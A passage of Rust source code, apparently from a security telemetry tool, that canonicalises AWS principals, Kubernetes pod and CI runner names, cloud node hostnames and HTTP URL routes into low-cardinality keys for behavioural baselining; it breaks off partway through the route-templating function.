// SPDX-License-Identifier: AGPL-3.0-or-later

//! Deterministic canonicalization & structural skeletonizers (`OCSFSKL1`).
//!
//! Transforms ephemeral/high-cardinality telemetry strings (AWS AssumedRole
//! sessions, k8s pod hashes, CI runners, REST URLs with IDs/UUIDs/tokens,
//! raw command lines, User-Agent strings, cloud/IdP operations) into stable,
//! low-cardinality baselinable keys while preserving security-relevant
//! discarded tokens (such as URL object IDs for IDOR/enumeration HLLs).

use std::collections::{BTreeSet, HashMap, HashSet};
use std::net::{IpAddr, Ipv6Addr, SocketAddr};

/// Hard per-host cap on distinct admitted route templates to bound ledger RAM
/// under scanner storms (`4,096` routes × 48 B HLL ≈ 192 KiB).
pub const MAX_ROUTES_PER_HOST: usize = 4096;

/// Overflow route bucket emitted once a host exceeds [`MAX_ROUTES_PER_HOST`].
pub const OVERFLOW_ROUTE: &str = "/<OVERFLOW>";

/// Defensive byte cap on canonical subject identifiers.
const MAX_CANONICAL_SUBJECT_BYTES: usize = 256;
/// Defensive byte cap on skeletonized command lines.
const MAX_CMDLINE_SKELETON_BYTES: usize = 512;
/// Defensive cap on discarded ID tokens retained per URL.
const MAX_DISCARDED_IDS_PER_URL: usize = 16;
/// Defensive byte cap per discarded ID token.
const MAX_DISCARDED_ID_BYTES: usize = 128;
/// Defensive cap on extracted query parameter names per URL.
const MAX_PARAM_NAMES_PER_URL: usize = 32;

/// Placeholder subject strings that must NEVER become baselined subjects.
const PLACEHOLDER_SUBJECTS: &[&str] = &[
    "",
    "-",
    "--",
    "unknown",
    "<unknown>",
    "(unknown)",
    "none",
    "(none)",
    "null",
    "(null)",
    "nil",
    "n/a",
    "na",
    "undefined",
    "anonymous",
    "unassigned",
    "system:anonymous",
    "empty",
];

fn truncate_utf8(s: &str, max_bytes: usize) -> &str {
    if s.len() <= max_bytes {
        return s;
    }
    let mut end = max_bytes;
    while end > 0 && !s.is_char_boundary(end) {
        end -= 1;
    }
    &s[..end]
}

fn is_placeholder(lower: &str) -> bool {
    PLACEHOLDER_SUBJECTS.contains(&lower)
        || lower.chars().all(|c| c.is_control() || c.is_whitespace() || c == '-')
}

/// Canonicalize a subject identity (principal, workload, runner) for stable
/// behavioral baselining.
///
/// Transformations applied deterministically:
/// 1. Trim whitespace/enclosing quotes and reject placeholder values (`unknown`,
///    `-`, `none`, `null`, `n/a`, etc.).
/// 2. **AWS STS / IAM ARN:**
///    - `arn:aws*:sts::<acct>:assumed-role/<role>/<session>`: ephemeral/machine/
///      automation sessions (`i-...`, `botocore-session-...`, `aws-sdk-...`,
///      `session-...`, `sess-...`, UUIDs, timestamps, k8s pods, CI/deploy hashes)
///      fold to `<role>`; named human/SSO actor sessions preserve `<role>/<session>`
///      so an attacker assuming a low-privilege role cannot spoof an admin/SSO
///      principal via `RoleSessionName`.
///    - `federated-user/<name>` and `iam::<acct>:user/[path/]<name>` → `<name>`.
///    - `iam::<acct>:role/[path/]<role>` → `<role>`.
/// 3. **Explicit Kubernetes pod context (`pod:<name>` / `k8s:[<ns>/]<name>`):**
///    folds Deployment, single-hash, and StatefulSet ordinal (`<sts>-<ord>`) pods.
/// 4. **Internal ephemeral FQDN suffix stripping (matching ephemeral workloads only):**
///    strips `.svc.cluster.local`, `.pod.cluster.local`, `.cluster.local`, `.ec2.internal`,
///    `.compute.internal`, and `.internal` down to the first DNS label *only* before ephemeral
///    CI runner, cloud node, and Kubernetes hashed pod matchers (ordinary FQDNs like
///    `db-01.corp.local` and non-ephemeral internal hosts remain intact).
/// 5. **CI runners:** `gh-runner-`, `github-runner-`, `gitlab-runner-`, `buildkite-agent-`,
///    `jenkins-agent-`, `circleci-runner-`, `codebuild-`, `runner-` fold `<prefix>-<pool>-<id>`
///    to `<pool>` and `<prefix>-<id>` to `<prefix>`.
/// 6. **Cloud ephemeral nodes:** `gke-<cluster>-<pool>-<8hex>-<4..5alnum>` → `gke-<cluster>-<pool>`,
///    `aks-<pool>-<8digits>-vmss<alnum>` → `aks-<pool>`, `<asg>-i-<8..17hex>` → `<asg>`.
/// 7. **Unprefixed Kubernetes hashed pods (single DNS label, no dots/slashes/@):**
///    - Deployment pod `<deploy>-<rs-hash(8..=10 high-entropy alnum w/ digit+alpha)>-<pod-hash(5 alnum)>` → `<deploy>`
///    - Ephemeral hex-hash pod `<workload>-<hex(8..=16 w/ digit+alpha)>` → `<workload>`
///    Bare `<name>-<digits>` labels (e.g. `dev-01`, `fin-03`, `sre-02`, `ws-fin-01`,
///    `alice-01`) and real server hostnames (`srv-sql2019-node1`, `web-prod01-east1`,
///    `db-pg16-node01`, `app-v2026-main1`, `dc-01`) are NEVER folded without an explicit
///    `pod:`/`k8s:` prefix.
/// 8. Lowercased, trimmed, and bounded to 256 bytes on a UTF-8 char boundary.
pub fn canonical_subject(raw: &str) -> Option<String> {
    let trimmed = raw
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim();
    if trimmed.is_empty() {
        return None;
    }
    // Strip embedded control characters (prevent spoofing via \0, \r, \n).
    let cleaned: String = trimmed
        .chars()
        .filter(|c| !c.is_control())
        .collect();
    let lower = cleaned.trim().to_ascii_lowercase();
    if is_placeholder(&lower) {
        return None;
    }

    // 1. AWS STS AssumedRole / FederatedUser / IAM User & Role ARN canonicalization.
    if let Some(principal) = parse_aws_principal_subject(&lower) {
        if !is_placeholder(&principal) {
            return Some(truncate_utf8(&principal, MAX_CANONICAL_SUBJECT_BYTES).to_string());
        }
        return None;
    }

    // 2. Explicit Kubernetes pod/workload context (`pod:` / `k8s:` prefix) — the ONLY
    // place where StatefulSet numeric ordinals (`<sts>-<ord>`) are folded.
    if let Some(workload) = parse_explicit_k8s_pod_workload(&lower) {
        if !is_placeholder(&workload) {
            return Some(truncate_utf8(&workload, MAX_CANONICAL_SUBJECT_BYTES).to_string());
        }
        return None;
    }

    // Strip well-known internal ephemeral DNS suffixes into the first label *only*
    // for ephemeral runner/cloud-node/pod matchers; non-matching FQDNs remain intact.
    let (candidate, explicit_k8s_fqdn) = ephemeral_host_candidate(&lower);

    // 3. CI runner canonicalization (`gh-runner-`, `github-runner-`, `gitlab-runner-`,
    // `buildkite-agent-`, `jenkins-agent-`, `circleci-runner-`, `codebuild-`, `runner-`).
    if let Some(pool) = parse_ci_runner_pool(candidate) {
        if !is_placeholder(pool) {
            return Some(truncate_utf8(pool, MAX_CANONICAL_SUBJECT_BYTES).to_string());
        }
    }

    // 4. Cloud ephemeral node pools (GKE, AKS VMSS, AWS ASG `<asg>-i-<hex>`).
    if is_k8s_pod_label(candidate) {
        if let Some(node_pool) = parse_cloud_ephemeral_node(candidate) {
            if !is_placeholder(node_pool) {
                return Some(truncate_utf8(node_pool, MAX_CANONICAL_SUBJECT_BYTES).to_string());
            }
        }
    }

    // 5. Unprefixed Kubernetes hashed pod canonicalization (strictly 8..=10-char
    // Deployment/ReplicaSet hashes or random-hex pod suffixes so real server hostnames
    // like `srv-sql2019-node1`, `web-prod01-east1`, `db-pg16-node01`, `app-v2026-main1`,
    // `dc-01`, and numbered users/workstations are never mangled).
    if is_k8s_pod_label(candidate) {
        if let Some(workload) = parse_k8s_hashed_pod_workload(candidate, explicit_k8s_fqdn) {
            if !is_placeholder(workload) {
                return Some(truncate_utf8(workload, MAX_CANONICAL_SUBJECT_BYTES).to_string());
            }
        }
    }

    Some(truncate_utf8(&lower, MAX_CANONICAL_SUBJECT_BYTES).to_string())
}

/// Strip well-known internal ephemeral FQDN suffixes down to the first DNS label
/// *only* for ephemeral pod/runner/cloud-node matching. Returns `(candidate_label, is_k8s_cluster_fqdn)`.
/// Ordinary FQDNs (e.g. `db-01.corp.local`) are returned untouched.
fn ephemeral_host_candidate(lower: &str) -> (&str, bool) {
    const K8S_CLUSTER_SUFFIXES: &[&str] = &[
        ".svc.cluster.local",
        ".pod.cluster.local",
        ".cluster.local",
    ];
    if K8S_CLUSTER_SUFFIXES
        .iter()
        .any(|suffix| lower.ends_with(suffix))
    {
        return (lower.split('.').next().unwrap_or(lower), true);
    }
    const OTHER_EPHEMERAL_SUFFIXES: &[&str] = &[
        ".ec2.internal",
        ".compute.internal",
        ".internal",
    ];
    if OTHER_EPHEMERAL_SUFFIXES
        .iter()
        .any(|suffix| lower.ends_with(suffix))
    {
        (lower.split('.').next().unwrap_or(lower), false)
    } else {
        (lower, false)
    }
}

/// Derive a deterministic structural peer cohort for a subject so peer-group
/// damping compares like-with-like (e.g., workstations vs domain controllers,
/// service accounts vs human users, AWS IAM roles by role prefix).
pub fn derive_subject_cohort(subject: &str, subject_kind: &str) -> String {
    let trimmed = subject
        .trim()
        .trim_matches(|c| c == '"' || c == '\'')
        .trim();
    if trimmed.is_empty() {
        return "default".to_string();
    }
    let cleaned: String = trimmed.chars().filter(|c| !c.is_control()).collect();
    let lower = cleaned.trim().to_ascii_lowercase();
    if is_placeholder(&lower) {
        return "default".to_string();
    }
    let kind = subject_kind.trim().to_ascii_lowercase();
    match kind.as_str() {
        "host" | "device" | "endpoint" | "workstation" | "server" => {
            let shape = canonicalize_hostname_shape(&lower);
            if shape.is_empty() {
                "default".to_string()
            } else {
                shape
            }
        }
        "user" | "principal" | "iam_role" | "service" | "account" | "actor" => {
            // Canonicalize raw AWS ARNs first so role prefixes match consistently.
            let norm = if lower.starts_with("arn:aws") {
                parse_aws_principal_subject(&lower).unwrap_or(lower)
            } else {
                lower
            };
            // AWS role prefix before `/` (e.g. `sre-ops/alice@corp.example` -> `role:sre-ops`).
            if let Some((role_prefix, rest)) = norm.split_once('/') {
                let rp = role_prefix.trim();
                if !rp.is_empty() && !rest.trim().is_empty() && !rp.contains('@') {
                    return format!("role:{}", truncate_utf8(rp, 64));
                }
            }
            // Strip Windows `DOMAIN\` qualifier and email `@domain` when inspecting account prefix.
            let after_domain = norm.rsplit('\\').next().unwrap_or(&norm);
            let leaf = after_domain.split('@').next().unwrap_or(after_domain).trim();
            if leaf.starts_with("svc-") || leaf.starts_with("svc_") {
                "svc".to_string()
            } else if leaf.starts_with("sa-") || leaf.starts_with("sa_") {
                "sa".to_string()
            } else if leaf.starts_with("bot-")
                || leaf.starts_with("bot_")
                || leaf.ends_with("[bot]")
            {
                "bot".to_string()
            } else if leaf.starts_with("admin-")
                || leaf.starts_with("admin_")
                || leaf.starts_with("breakglass")
                || leaf.starts_with("break-glass")
            {
                "admin".to_string()
            } else {
                "default".to_string()
            }
        }
        _ => "default".to_string(),
    }
}

/// Extract canonical principal from AWS STS / IAM ARNs:
/// - `arn:aws*:sts:<region>:<acct>:assumed-role/<role>[/<session>]`:
///   preserves `<role>/<session>` for named human/SSO actor sessions (preventing
///   session-name spoofing across roles) while folding ephemeral/machine sessions
///   onto `<role>`.
/// - `arn:aws*:sts:<region>:<acct>:federated-user/<user>` → `<user>`.
/// - `arn:aws*:iam::<acct>:user/[path/]<user>` → `<user>`.
/// - `arn:aws*:iam::<acct>:role/[path/]<role>` → `<role>`.
fn parse_aws_principal_subject(lower: &str) -> Option<String> {
    if !lower.starts_with("arn:aws") {
        return None;
    }
    let mut parts = lower.splitn(6, ':');
    let arn = parts.next()?;
    let partition = parts.next()?;
    let service = parts.next()?;
    let _region = parts.next()?;
    let _account = parts.next()?;
    let resource = parts.next()?;
    if arn != "arn" || !partition.starts_with("aws") {
        return None;
    }
    match service {
        "sts" => {
            if let Some(rest) = resource.strip_prefix("assumed-role/") {
                let mut segs = rest.splitn(2, '/');
                let role = segs.next()?.trim();
                if role.is_empty() {
                    return None;
                }
                if let Some(session_raw) = segs.next() {
                    let session = session_raw.trim();
                    if !session.is_empty() && !is_ephemeral_sts_session(role, session) {
                        return Some(format!("{role}/{session}"));
                    }
                }
                return Some(role.to_string());
            }
            if let Some(rest) = resource.strip_prefix("federated-user/") {
                let user = rest.rsplit('/').next()?.trim();
                return (!user.is_empty()).then(|| user.to_string());
            }
            None
        }
        "iam" => {
            if let Some(rest) = resource.strip_prefix("user/") {
                let user = rest.rsplit('/').next()?.trim();
                return (!user.is_empty()).then(|| user.to_string());
            }
            if let Some(rest) = resource.strip_prefix("role/") {
                let role = rest.rsplit('/').next()?.trim();
                return (!role.is_empty()).then(|| role.to_string());
            }
            None
        }
        _ => None,
    }
}

fn looks_like_email(s: &str) -> bool {
    let Some((local, domain)) = s.split_once('@') else {
        return false;
    };
    !local.is_empty()
        && !domain.is_empty()
        && !domain.contains('@')
        && !s.bytes().any(|b| b.is_ascii_whitespace())
}

/// True when an AWS STS `RoleSessionName` is an ephemeral machine/SDK/automation/pod
/// session (and should fold onto its assumed role) rather than a stable human/named actor.
fn is_ephemeral_sts_session(role: &str, session: &str) -> bool {
    if session.is_empty() || is_placeholder(session) || session == role {
        return true;
    }
    // Stable email principals (AWS IAM Identity Center / Okta / Entra SAML SSO) always preserve.
    if looks_like_email(session) {
        return false;
    }
    // Pure numeric session names (Unix timestamps / counters).
    if session.bytes().all(|b| b.is_ascii_digit()) {
        return true;
    }
    // UUID / GUID session names.
    if is_uuid(session) {
        return true;
    }
    // EC2 instance IDs (`i-0abc123def456`).
    if let Some(inst) = session.strip_prefix("i-") {
        if inst.len() >= 8 && inst.bytes().all(|b| b.is_ascii_hexdigit()) {
            return true;
        }
    }
    // EC2 internal IP DNS names (`ip-10-0-1-25.ec2.internal`).
    if let Some(rest) = session.strip_prefix("ip-") {
        if rest.bytes().next().is_some_and(|b| b.is_ascii_digit()) {
            return true;
        }
    }
    // Pure hex token (`len >= 8`).
    if session.len() >= 8 && session.bytes().all(|b| b.is_ascii_hexdigit()) {
        return true;
    }
    // Known AWS SDK, CLI, compute, and CI/CD automation session prefixes.
    const EPHEMERAL_PREFIXES: &[&str] = &[
        "botocore-session-",
        "aws-sdk-",
        "aws-go-sdk-",
        "aws-cli-",
        "aws-session-",
        "aws-amplify-",
        "session-",
        "sess-",
        "sts-session-",
        "auto-session-",
        "console-session-",
        "ecs-execute-command-",
        "ecs-task-",
        "eks-",
        "fargate-",
        "backplane-",
        "sagemaker-",
        "codebuild-",
        "codedeploy-",
        "cloudformation-",
        "stepfunctions-",
        "glue-",
        "emr-",
        "batch-",
        "lambda-",
        "terraform-",
        "opentofu-",
        "pulumi-",
        "ansible-",
        "packer-",
        "github-",
        "gitlab-",
        "circleci-",
        "jenkins-",
        "buildkite-",
        "runner-",
        "ci-",
        "deploy-",
        "release-",
        "pipeline-",
        "workflow-",
        "job-",
        "task-",
        "worker-",
        "pod-",
        "cron-",
    ];
    if EPHEMERAL_PREFIXES.iter().any(|p| session.starts_with(p)) {
        return true;
    }
    // Kubernetes Deployment / hashed pod name used as STS session (IRSA / EKS node role).
    if is_k8s_pod_label(session) && parse_k8s_hashed_pod_workload(session, false).is_some() {
        return true;
    }
    // Trailing `-<uuid>` or `_<uuid>`.
    if session.len() > 37 {
        let sep_idx = session.len() - 37;
        if matches!(session.as_bytes()[sep_idx], b'-' | b'_')
            && session.get(sep_idx + 1..).is_some_and(is_uuid)
        {
            return true;
        }
    }
    // Trailing ephemeral suffix after `-` or `_`: Unix epoch, 8+ hex hash, or 12+ mixed alnum token.
    if let Some((prefix, suffix)) = session.rsplit_once(['-', '_']) {
        if !prefix.is_empty() && !suffix.is_empty() {
            if is_unix_epoch_ts(suffix) {
                return true;
            }
            if suffix.len() >= 8 && suffix.bytes().all(|b| b.is_ascii_hexdigit()) {
                return true;
            }
            if suffix.len() >= 12
                && suffix.bytes().all(|b| b.is_ascii_alphanumeric())
                && suffix.bytes().any(|b| b.is_ascii_digit())
                && suffix.bytes().any(|b| b.is_ascii_alphabetic())
            {
                return true;
            }
        }
    }
    false
}

/// Extract `<pool>` from `<prefix>-<pool>-<id>` or `<prefix>` from `<prefix>-<id>`
/// across recognized CI/CD runner naming schemes (`gh-runner-`, `github-runner-`,
/// `gitlab-runner-`, `buildkite-agent-`, `jenkins-agent-`, `circleci-runner-`,
/// `codebuild-`, `runner-`).
fn parse_ci_runner_pool(lower: &str) -> Option<&str> {
    if !is_k8s_pod_label(lower) {
        return None;
    }
    const PREFIXES: &[(&str, &str)] = &[
        ("github-runner-", "github-runner"),
        ("gitlab-runner-", "gitlab-runner"),
        ("circleci-runner-", "circleci-runner"),
        ("buildkite-agent-", "buildkite-agent"),
        ("jenkins-agent-", "jenkins-agent"),
        ("gh-runner-", "gh-runner"),
        ("codebuild-", "codebuild"),
        ("runner-", "runner"),
    ];
    let (prefix_name, body) = PREFIXES
        .iter()
        .find_map(|&(pfx, name)| lower.strip_prefix(pfx).map(|rest| (name, rest)))?;
    if body.is_empty() {
        return None;
    }
    let looks_like_id = |id: &str| -> bool {
        !id.is_empty()
            && id.bytes().all(|b| b.is_ascii_alphanumeric())
            && (id.bytes().any(|b| b.is_ascii_digit())
                || (id.len() >= 4 && id.bytes().all(|b| b.is_ascii_hexdigit())))
    };
    // UUID body (`<prefix>-<uuid>` -> `<prefix>`, `<prefix>-<pool>-<uuid>` -> `<pool>`).
    if is_uuid(body) {
        return Some(prefix_name);
    }
    if body.len() > 37 && body.as_bytes()[body.len() - 37] == b'-' {
        let (pool, tail) = body.split_at(body.len() - 37);
        if !pool.is_empty() && is_uuid(&tail[1..]) {
            return Some(pool);
        }
    }
    // `<prefix>-<pool>-<id>` -> `<pool>`.
    if let Some((pool, id)) = body.rsplit_once('-') {
        if !pool.is_empty() && looks_like_id(id) {
            return Some(pool);
        }
        return None;
    }
    // `<prefix>-<numeric/hex id>` (e.g. `gh-runner-04921`) -> `<prefix>`.
    if looks_like_id(body) {
        return Some(prefix_name);
    }
    None
}

/// Fold ephemeral cloud autoscaling nodes onto their stable pool/ASG identity:
/// - GKE node: `gke-<cluster>-<pool>-<8hex>-<4..=5alnum>` → `gke-<cluster>-<pool>`
/// - AKS VMSS node: `aks-<pool>-<8digits>-vmss<alnum>` → `aks-<pool>`
/// - AWS ASG node: `<asg>-i-<8..=17hex>` → `<asg>`
/// Never folds bare `<name>-<digits>` hostnames (`dev-01`, `ws-fin-01`, `alice-01`).
fn parse_cloud_ephemeral_node(lower: &str) -> Option<&str> {
    // 1. GKE: `gke-<cluster>-<pool>-<8hex>-<4..=5alnum>`
    if lower.starts_with("gke-") {
        if let Some((prefix_with_hex, node_hash)) = lower.rsplit_once('-') {
            if (4..=5).contains(&node_hash.len())
                && node_hash
                    .bytes()
                    .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
            {
                if let Some((pool_prefix, hex_hash)) = prefix_with_hex.rsplit_once('-') {
                    if hex_hash.len() == 8
                        && hex_hash.bytes().all(|b| b.is_ascii_hexdigit())
                        && pool_prefix.len() > "gke-".len()
                        && pool_prefix.bytes().any(|b| b.is_ascii_alphabetic())
                    {
                        return Some(pool_prefix);
                    }
                }
            }
        }
    }

    // 2. AKS VMSS: `aks-<pool>-<8digits>-vmss<alnum>`
    if lower.starts_with("aks-") {
        if let Some((prefix_with_digits, vmss_tail)) = lower.rsplit_once('-') {
            if let Some(vmss_id) = vmss_tail.strip_prefix("vmss") {
                if !vmss_id.is_empty()
                    && vmss_id
                        .bytes()
                        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
                {
                    if let Some((pool_prefix, digits)) = prefix_with_digits.rsplit_once('-') {
                        if digits.len() == 8
                            && digits.bytes().all(|b| b.is_ascii_digit())
                            && pool_prefix.len() > "aks-".len()
                        {
                            return Some(pool_prefix);
                        }
                    }
                }
            }
        }
    }

    // 3. AWS Auto Scaling Group EC2 hostname: `<asg>-i-<8..=17hex>`
    if let Some((asg, inst_hex)) = lower.rsplit_once("-i-") {
        if (8..=17).contains(&inst_hex.len())
            && inst_hex.bytes().all(|b| b.is_ascii_hexdigit())
            && !asg.is_empty()
            && asg.bytes().any(|b| b.is_ascii_alphabetic())
        {
            return Some(asg);
        }
    }

    None
}

fn is_k8s_pod_label(s: &str) -> bool {
    let bytes = s.as_bytes();
    if bytes.len() < 3 {
        return false;
    }
    bytes[0].is_ascii_alphanumeric()
        && bytes[bytes.len() - 1].is_ascii_alphanumeric()
        && bytes.iter().all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || *b == b'-')
}

/// Extract Kubernetes workload name when explicitly prefixed with `pod:` or `k8s:`
/// (with optional `<namespace>/` qualifier). Supports Deployment pods, ephemeral
/// hex-hash pods, and StatefulSet numeric ordinals (`<sts>-<ord>`).
fn parse_explicit_k8s_pod_workload(lower: &str) -> Option<String> {
    let rest = lower
        .strip_prefix("pod:")
        .or_else(|| lower.strip_prefix("k8s:"))?
        .trim();
    if rest.is_empty() {
        return None;
    }
    let (ns_prefix, pod_label) = match rest.rsplit_once('/') {
        Some((ns, pod)) if !ns.is_empty() && !pod.is_empty() => (Some(ns), pod),
        Some(_) => return None,
        None => (None, rest),
    };
    if !is_k8s_pod_label(pod_label) {
        return None;
    }
    let workload = parse_k8s_hashed_pod_workload(pod_label, true)
        .or_else(|| parse_explicit_k8s_hex_pod_workload(pod_label))
        .or_else(|| parse_k8s_statefulset_ordinal(pod_label))
        .unwrap_or(pod_label);
    if is_placeholder(workload) {
        return None;
    }
    Some(match ns_prefix {
        Some(ns) => format!("{ns}/{workload}"),
        None => workload.to_string(),
    })
}

/// Kubernetes `rand.SafeEncodeString` alphabet (`bcdfghjklmnpqrstvwxz2456789` — no vowels, no 0/1/3).
#[inline]
fn is_k8s_safe_encode_byte(b: u8) -> bool {
    matches!(
        b,
        b'b' | b'c' | b'd' | b'f' | b'g' | b'h' | b'j' | b'k' | b'l' | b'm'
            | b'n' | b'p' | b'q' | b'r' | b's' | b't' | b'v' | b'w' | b'x' | b'z'
            | b'2' | b'4' | b'5' | b'6' | b'7' | b'8' | b'9'
    )
}

/// Count digit/letter class transitions inside an alphanumeric token.
#[inline]
fn alnum_class_transitions(s: &str) -> usize {
    let bytes = s.as_bytes();
    if bytes.len() < 2 {
        return 0;
    }
    let mut transitions = 0usize;
    let mut prev_is_digit = bytes[0].is_ascii_digit();
    for &b in &bytes[1..] {
        let is_digit = b.is_ascii_digit();
        if is_digit != prev_is_digit {
            transitions += 1;
            prev_is_digit = is_digit;
        }
    }
    transitions
}

/// Reject common server/OS/version tokens (e.g. `sql2019`, `win2022`, `node01`, `prod01`, `v2026`).
fn looks_like_server_version_token(s: &str) -> bool {
    const SERVER_TOKEN_PREFIXES: &[&str] = &[
        "sql", "mssql", "mysql", "pgsql", "node", "prod", "win", "srv", "web", "app",
        "host", "east", "west", "main", "core", "edge", "data", "test", "stage", "dev",
        "rhel", "ubuntu", "debian", "centos", "oracle", "v20", "ver",
    ];
    SERVER_TOKEN_PREFIXES.iter().any(|pfx| {
        s.strip_prefix(pfx).is_some_and(|rest| {
            !rest.is_empty() && rest.bytes().next().is_some_and(|b| b.is_ascii_digit())
        })
    })
}

/// Strict Kubernetes ReplicaSet `pod-template-hash` validation (`8..=10` lowercase alphanumeric
/// chars containing at least one digit AND at least one lowercase letter, rejecting common
/// server/version tokens and requiring K8s hex or SafeEncode entropy).
fn is_k8s_replicaset_hash(rs_hash: &str, explicit_k8s_ctx: bool) -> bool {
    if !(8..=10).contains(&rs_hash.len()) {
        return false;
    }
    if !rs_hash
        .bytes()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
    {
        return false;
    }
    let has_digit = rs_hash.bytes().any(|b| b.is_ascii_digit());
    let has_alpha = rs_hash.bytes().any(|b| b.is_ascii_lowercase());
    if !has_digit || !has_alpha {
        return false;
    }
    if looks_like_server_version_token(rs_hash) {
        return false;
    }
    let is_hex = rs_hash.bytes().all(|b| b.is_ascii_hexdigit());
    let is_safe_encode = rs_hash.bytes().all(is_k8s_safe_encode_byte);
    let transitions = alnum_class_transitions(rs_hash);
    if explicit_k8s_ctx {
        (is_hex || is_safe_encode || transitions >= 2) && transitions >= 1
    } else {
        (is_hex || is_safe_encode) && transitions >= 2
    }
}

/// Kubernetes 5-character pod suffix validation.
/// Unprefixed hostnames accept valid K8s lowercase alphanumeric `[a-z0-9]{5}` suffixes (including
/// all-letter K8s `SafeEncodeString` suffixes like `kprst` which account for ~20% of real pods),
/// while excluding obvious real English/server suffix words (`node1`, `east1`, `west1`, `main1`,
/// `prod1`, `stage`, `alpha`, `beta1`, `local`, `admin`, etc.) and relying on the strict `8..=10`
/// mixed digit+letter ReplicaSet hash check to block real server hostnames.
fn is_k8s_pod_suffix(last: &str, explicit_k8s_ctx: bool) -> bool {
    if last.len() != 5
        || !last
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
    {
        return false;
    }
    if explicit_k8s_ctx {
        return true;
    }
    if looks_like_server_version_token(last) {
        return false;
    }
    const SERVER_SUFFIX_WORDS: &[&str] = &[
        "stage", "alpha", "beta1", "local", "admin", "hello", "proxy", "cache", "nodes", "hosts",
        "front", "south", "north",
    ];
    !SERVER_SUFFIX_WORDS.contains(&last)
}

/// Extract workload name from an unprefixed Kubernetes pod with an unmistakable
/// Deployment/ReplicaSet hash (`<deploy>-<8..=10 high-entropy alnum w/ digit+alpha>-<5 alnum>`)
/// or random mixed hex hash (`<workload>-<8..16 hex w/ digit+alpha>`).
///
/// Never folds bare `<name>-<digits>` labels or real server hostnames (`srv-sql2019-node1`,
/// `web-prod01-east1`, `db-pg16-node01`, `app-v2026-main1`, `dc-01`, `dev-01`, `ws-fin-01`).
fn parse_k8s_hashed_pod_workload(lower: &str, explicit_k8s_ctx: bool) -> Option<&str> {
    // Never fold UUIDs (e.g. Entra/Azure object GUIDs).
    if is_uuid(lower) {
        return None;
    }
    let (prefix, last) = lower.rsplit_once('-')?;

    // 1. Deployment pod: `<deploy>-<rs-hash(8..=10)>-<pod-hash(5)>`.
    if is_k8s_pod_suffix(last, explicit_k8s_ctx) {
        if let Some((deploy, rs_hash)) = prefix.rsplit_once('-') {
            if is_k8s_replicaset_hash(rs_hash, explicit_k8s_ctx)
                && !deploy.is_empty()
                && deploy.bytes().any(|b| b.is_ascii_alphabetic())
            {
                return Some(deploy);
            }
        }
    }

    // 2. Single-hash ephemeral container/pod: `<workload>-<hex(8..=16)>` with mixed
    // digits + hex letters (or >= 16 hex), excluding AWS resource ID prefixes.
    const AWS_RESOURCE_PREFIXES: &[&str] = &[
        "i", "eni", "sg", "vpc", "vol", "ami", "snap", "igw", "nat", "rtb", "acl", "subnet",
        "pcx", "vpce", "tgw", "eipalloc", "fl", "cwl", "kms",
    ];
    if (8..=16).contains(&last.len())
        && last.bytes().all(|b| b.is_ascii_hexdigit())
        && (last.len() >= 16
            || (last.bytes().any(|b| b.is_ascii_digit())
                && last.bytes().any(|b| matches!(b, b'a'..=b'f'))))
        && (prefix.len() >= 4 || (prefix.len() >= 3 && prefix.contains('-')))
        && prefix.bytes().any(|b| b.is_ascii_alphabetic())
        && !AWS_RESOURCE_PREFIXES.contains(&prefix)
    {
        return Some(prefix);
    }

    None
}

/// Inside explicit `pod:`/`k8s:` context, also fold pure-letter 8+ hex suffixes (e.g. `pod:api-worker-deadbeef`).
fn parse_explicit_k8s_hex_pod_workload(lower: &str) -> Option<&str> {
    if is_uuid(lower) {
        return None;
    }
    let (prefix, last) = lower.rsplit_once('-')?;
    if (8..=16).contains(&last.len())
        && last.bytes().all(|b| b.is_ascii_hexdigit())
        && prefix.len() >= 2
        && prefix.bytes().any(|b| b.is_ascii_alphabetic())
    {
        return Some(prefix);
    }
    None
}

/// StatefulSet ordinal folding (`<sts>-<ord>` where `<ord>` is 1..=4 ASCII digits).
/// Strictly gated behind explicit `pod:` / `k8s:` context via [`parse_explicit_k8s_pod_workload`].
fn parse_k8s_statefulset_ordinal(lower: &str) -> Option<&str> {
    let (prefix, last) = lower.rsplit_once('-')?;
    if (1..=4).contains(&last.len())
        && last.bytes().all(|b| b.is_ascii_digit())
        && prefix.len() >= 2
        && prefix.bytes().any(|b| b.is_ascii_alphabetic())
    {
        return Some(prefix);
    }
    None
}

// =============================================================================
// HTTP URL Route Templating & Discarded-ID Extraction
// =============================================================================

/// Result of deterministic HTTP URL path normalization.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RouteTemplateResult {
    /// Canonical route template (e.g. `/v1/orders/<INT>/items/<UUID>`).
    pub template: String,
    /// Raw variable tokens folded out of the path (UUIDs, ints, hex hashes,
    /// base64/JWT tokens, dates), suitable for feeding discarded-ID HLLs.
    pub discarded_ids: Vec<String>,
    /// Sorted, deduplicated query parameter names (keys only, values dropped)
    /// for detecting newly probed parameters.
    pub param_names: Vec<String>,
}

/// Normalize an HTTP URL or path into a low-cardinality route template while
/// returning the discarded ID tokens and query parameter names.
///
/// Folds:
/// - Canonical UUIDs (`8-4-4-4-12` hex) → `<UUID>`
/// - ISO dates/timestamps (`YYYY-MM-DD`, `YYYY-MM-DDTHH:...`) → `<DATE>`
/// - Pure numeric IDs (`[0-9]+`) → `<INT>`
/// - Hex hashes (`len >= 8`, with at least one digit or `len >= 16`) → `<HEX>`
/// - JWTs, base64/base64url tokens, and opaque high-entropy / prefixed IDs → `<TOK>`
pub fn route_template(raw_url_or_path: &str) -> RouteTemplateResult {
    let trimmed = raw_url_or_path.trim();
    if trimmed.is_empty() {
        return RouteTemplateResult {
            template: "/".to_string(),
            discarded_ids: Vec::new(),
            param_names: Vec::new(),
        };
    }

    // Strip scheme + authority if a full URL was supplied.
    let without_scheme = if let Some(idx) = trimmed.find("://") {
        let after = &trimmed[idx + 3..];
        match after.find(['/', '?', '#']) {
            Some(pos) => &after[pos..],
            None => "/",
        }
    } else {
        trimmed
    };

    // Strip fragment (`#...`).
    let without_frag = without_scheme.split('#').next().unwrap_or("");
    // Separate path and query string (`?...`).
    let (raw_path, raw_query) = match without_frag.split_once('?') {
        Some((p, q)) => (p, Some(q)),
        None => (without_frag, None),
    };

    // Extract sorted, deduplicated query parameter names (bounded).
    let mut param_set = BTreeSet::new();
    if let Some(q) = raw_query {
